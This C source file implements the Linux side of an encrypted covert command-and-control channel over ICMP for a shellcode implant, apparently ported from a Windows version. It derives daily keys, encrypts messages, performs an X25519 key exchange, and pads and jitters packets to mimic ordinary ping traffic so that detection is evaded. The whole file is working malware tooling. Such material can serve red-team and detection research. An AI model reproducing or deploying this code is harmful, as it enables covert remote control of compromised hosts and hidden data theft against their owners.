/*
 * ICMP covert protocol implementation for Linux shellcode.
 *
 * Crypto and wire format are identical to the Windows shellcode
 * (shellcode_proto.c). Only the platform-specific calls differ:
 *   - Random bytes: getrandom syscall (was BCryptGenRandom)
 *   - Timestamps: clock_gettime (was GetSystemTimeAsFileTime)
 */

#include "shellcode_proto.h"
#include "linux_syscall.h"
#include "monocypher.h"

/* ── Inline helpers ──────────────────────────────────────────────── */

static void sc_p_memcpy(void *dst, const void *src, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    const uint8_t *s = (const uint8_t *)src;
    while (n--) *d++ = *s++;
}

static void sc_p_memset(void *dst, int c, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    while (n--) *d++ = (uint8_t)c;
}

/* ── Random bytes ────────────────────────────────────────────────── */

void sc_random_bytes(uint8_t *buf, uint32_t len)
{
    sys_random_bytes(buf, len);
}

/* ── Key derivation (identical to Windows) ───────────────────────── */

void sc_derive_keys(sc_session_t *session, const sc_config_t *config)
{
    /* ts_mask = blake2b-256("icmp-ts-v1" || seed)[0:8] */
    {
        const char domain[] = "icmp-ts-v1";
        uint8_t msg[10 + SC_PROTO_SEED_SIZE];
        sc_p_memcpy(msg, domain, 10);
        sc_p_memcpy(msg + 10, config->protocol_seed, SC_PROTO_SEED_SIZE);
        uint8_t hash[32];
        crypto_blake2b(hash, 32, msg, sizeof(msg));
        sc_p_memcpy(session->ts_mask, hash, 8);
    }

    /* daily_key = blake2b("icmp-epoch-v1" || seed || epoch_day_le32) */
    uint8_t daily_key[32];
    {
        struct timespec ts;
        if (sys_clock_gettime(CLOCK_REALTIME, &ts) == 0) {
            uint32_t epoch_day = (uint32_t)(ts.tv_sec / 86400);

            const char domain[] = "icmp-epoch-v1";
            uint8_t msg[13 + SC_PROTO_SEED_SIZE + 4];
            sc_p_memcpy(msg, domain, 13);
            sc_p_memcpy(msg + 13, config->protocol_seed, SC_PROTO_SEED_SIZE);
            sc_p_memcpy(msg + 13 + SC_PROTO_SEED_SIZE, &epoch_day, 4);
            uint8_t hash[32];
            crypto_blake2b(hash, 32, msg, sizeof(msg));
            sc_p_memcpy(daily_key, hash, 32);
        } else {
            sc_p_memset(daily_key, 0, 32);
        }
    }

    /* init_key = blake2b("icmp-init-v1" || server_pubkey || seed || daily_key) */
    {
        const char domain[] = "icmp-init-v1";
        uint8_t msg[12 + SC_X25519_KEY_SIZE + SC_PROTO_SEED_SIZE + 32];
        sc_p_memcpy(msg, domain, 12);
        sc_p_memcpy(msg + 12, config->server_pubkey, SC_X25519_KEY_SIZE);
        sc_p_memcpy(msg + 12 + SC_X25519_KEY_SIZE, config->protocol_seed, SC_PROTO_SEED_SIZE);
        sc_p_memcpy(msg + 12 + SC_X25519_KEY_SIZE + SC_PROTO_SEED_SIZE, daily_key, 32);
        uint8_t hash[32];
        crypto_blake2b(hash, 32, msg, sizeof(msg));
        sc_p_memcpy(session->init_key, hash, 32);
    }

    crypto_wipe(daily_key, 32);
}

/* ── Timestamp masking ───────────────────────────────────────────── */

static void build_masked_timestamp(uint8_t *out_ts, const uint8_t *ts_mask)
{
    struct timespec ts;
    if (sys_clock_gettime(CLOCK_REALTIME, &ts) == 0) {
        uint32_t sec = (uint32_t)ts.tv_sec;
        uint32_t usec = (uint32_t)(ts.tv_nsec / 1000);
        sc_p_memcpy(out_ts, &sec, 4);
        sc_p_memcpy(out_ts + 4, &usec, 4);
    } else {
        sc_random_bytes(out_ts, 8);
    }

    for (int i = 0; i < 8; i++)
        out_ts[i] ^= ts_mask[i];
}

/* ── Protocol encode (identical wire format to Windows) ──────────── */

int sc_proto_encode(sc_session_t *session, uint8_t msg_type, uint8_t flags,
                    const uint8_t *payload, uint16_t payload_len,
                    uint8_t *out_buf, uint16_t *out_len)
{
    uint8_t timestamp[SC_PROTO_TIMESTAMP_SIZE];
    build_masked_timestamp(timestamp, session->ts_mask);

    /* Inner plaintext: [seq(4)] [type(1)] [flags(1)] [fragid(2)] [payload(N)] */
    uint16_t inner_len = SC_PROTO_INNER_HEADER_SIZE + payload_len;
    uint8_t inner[SC_ICMP_MAX_DATA_SIZE];
    sc_p_memcpy(inner, &session->tx_counter, 4);
    inner[4] = msg_type;
    inner[5] = flags;
    uint16_t frag_id = 0;
    sc_p_memcpy(inner + 6, &frag_id, 2);
    if (payload && payload_len > 0)
        sc_p_memcpy(inner + SC_PROTO_INNER_HEADER_SIZE, payload, payload_len);

    uint8_t nonce[SC_PROTO_NONCE_SIZE];
    sc_random_bytes(nonce, SC_PROTO_NONCE_SIZE);

    const uint8_t *key;
    if (msg_type == SC_MSG_INIT_REQ || msg_type == SC_MSG_INIT_RSP)
        key = session->init_key;
    else
        key = session->shared_secret;

    uint8_t ciphertext[SC_ICMP_MAX_DATA_SIZE];
    uint8_t mac[SC_PROTO_MAC_SIZE];
    crypto_aead_lock(ciphertext, mac, key, nonce,
                     timestamp, SC_PROTO_TIMESTAMP_SIZE,
                     inner, inner_len);

    /* Assemble: timestamp(8) + nonce(24) + ciphertext(N) + mac(16) */
    uint16_t offset = 0;
    sc_p_memcpy(out_buf + offset, timestamp, SC_PROTO_TIMESTAMP_SIZE);
    offset += SC_PROTO_TIMESTAMP_SIZE;
    sc_p_memcpy(out_buf + offset, nonce, SC_PROTO_NONCE_SIZE);
    offset += SC_PROTO_NONCE_SIZE;
    sc_p_memcpy(out_buf + offset, ciphertext, inner_len);
    offset += inner_len;
    sc_p_memcpy(out_buf + offset, mac, SC_PROTO_MAC_SIZE);
    offset += SC_PROTO_MAC_SIZE;

    /* Pad to Linux ping default size (56 bytes for consistency) */
    uint16_t target = 56;
    if (msg_type == SC_MSG_HEARTBEAT || msg_type == SC_MSG_POLL || msg_type == SC_MSG_ACK) {
        uint8_t jitter_byte;
        sc_random_bytes(&jitter_byte, 1);
        int16_t jitter = (int16_t)(jitter_byte % 13) - 6;
        target = (uint16_t)(56 + jitter);
        if (target < offset) target = offset;
        if (target > SC_ICMP_MAX_DATA_SIZE) target = SC_ICMP_MAX_DATA_SIZE;
    } else {
        if (offset < 56) target = 56;
        else target = offset;
        uint8_t extra;
        sc_random_bytes(&extra, 1);
        target += (extra % 16);
        if (target > SC_ICMP_MAX_DATA_SIZE) target = SC_ICMP_MAX_DATA_SIZE;
    }

    if (target > offset) {
        for (uint16_t p = 0; offset < target; p++, offset++)
            out_buf[offset] = 'a' + (p % 23);
    }

    *out_len = offset;
    session->tx_counter++;
    return 0;
}

/* ── Protocol decode (identical to Windows) ──────────────────────── */

int sc_proto_decode(sc_session_t *session, const uint8_t *data, uint16_t data_len,
                    sc_decoded_pkt_t *pkt)
{
    if (data_len < SC_PROTO_OVERHEAD + SC_PROTO_INNER_HEADER_SIZE)
        return -1;

    const uint8_t *masked_ts = data;
    const uint8_t *nonce = data + SC_PROTO_TIMESTAMP_SIZE;
    const uint8_t *blob = data + SC_PROTO_TIMESTAMP_SIZE + SC_PROTO_NONCE_SIZE;
    uint16_t blob_len = data_len - SC_PROTO_TIMESTAMP_SIZE - SC_PROTO_NONCE_SIZE;

    uint16_t min_ct_mac = SC_PROTO_MAC_SIZE + SC_PROTO_INNER_HEADER_SIZE;
    int max_strip = (int)blob_len - (int)min_ct_mac;
    if (max_strip < 0) return -1;
    if (max_strip > 256) max_strip = 256;

    const uint8_t *keys[2] = { session->shared_secret, session->init_key };
    int num_keys = (session->state >= 2) ? 2 : 1;
    if (session->state < 2) {
        keys[0] = session->init_key;
        num_keys = 1;
    }

    for (int k = 0; k < num_keys; k++) {
        for (int strip = 0; strip <= max_strip; strip++) {
            uint16_t try_len = blob_len - (uint16_t)strip;
            if (try_len < min_ct_mac) break;

            uint16_t ct_len = try_len - SC_PROTO_MAC_SIZE;
            const uint8_t *ct = blob;
            const uint8_t *mac = blob + ct_len;

            uint8_t plaintext[SC_ICMP_MAX_DATA_SIZE];
            if (crypto_aead_unlock(plaintext, mac, keys[k], nonce,
                                   masked_ts, SC_PROTO_TIMESTAMP_SIZE,
                                   ct, ct_len) == 0) {
                if (ct_len < SC_PROTO_INNER_HEADER_SIZE) continue;

                sc_p_memcpy(&pkt->seq_num, plaintext, 4);
                pkt->msg_type = plaintext[4];
                pkt->flags = plaintext[5];
                sc_p_memcpy(&pkt->frag_id, plaintext + 6, 2);

                pkt->payload_len = ct_len - SC_PROTO_INNER_HEADER_SIZE;
                if (pkt->payload_len > 0 && pkt->payload_len <= SC_MAX_PAYLOAD_PER_PACKET) {
                    sc_p_memcpy(pkt->payload, plaintext + SC_PROTO_INNER_HEADER_SIZE,
                               pkt->payload_len);
                }

                session->rx_counter++;
                return 0;
            }
        }
    }

    return -1;
}

/* ── Key exchange (identical to Windows) ─────────────────────────── */

int sc_key_exchange(sc_session_t *session, icmp_transport_t *icmp)
{
    sc_random_bytes(session->local_private_key, SC_X25519_KEY_SIZE);
    crypto_x25519_public_key(session->local_public_key, session->local_private_key);

    uint8_t pkt_buf[SC_ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0;
    if (sc_proto_encode(session, SC_MSG_INIT_REQ, SC_FLAG_SINGLE,
                        session->local_public_key, SC_X25519_KEY_SIZE,
                        pkt_buf, &pkt_len) != 0)
        return -1;

    uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
    uint16_t reply_len = 0;
    if (icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                reply_buf, &reply_len, 10000) != 0)
        return -1;

    sc_decoded_pkt_t reply;
    for (int tries = 0; tries < 3; tries++) {
        if (sc_proto_decode(session, reply_buf, reply_len, &reply) == 0
            && reply.msg_type == SC_MSG_INIT_RSP
            && reply.payload_len == SC_X25519_KEY_SIZE) {
            break;
        }
        if (tries < 2) {
            if (icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                        reply_buf, &reply_len, 10000) != 0)
                return -1;
        } else {
            return -1;
        }
    }

    sc_p_memcpy(session->remote_public_key, reply.payload, SC_X25519_KEY_SIZE);
    uint8_t raw_secret[SC_X25519_KEY_SIZE];
    crypto_x25519(raw_secret,
                  session->local_private_key,
                  session->remote_public_key);

    int zero = 1;
    for (int i = 0; i < SC_X25519_KEY_SIZE; i++) {
        if (raw_secret[i] != 0) { zero = 0; break; }
    }
    if (zero) return -1;

    {
        const char domain[] = "icmp-c2-key-v1";
        uint8_t msg[14 + SC_X25519_KEY_SIZE];
        sc_p_memcpy(msg, domain, 14);
        sc_p_memcpy(msg + 14, raw_secret, SC_X25519_KEY_SIZE);
        crypto_blake2b(session->shared_secret, 32, msg, sizeof(msg));
    }
    crypto_wipe(raw_secret, SC_X25519_KEY_SIZE);

    session->state = 2;
    return 0;
}
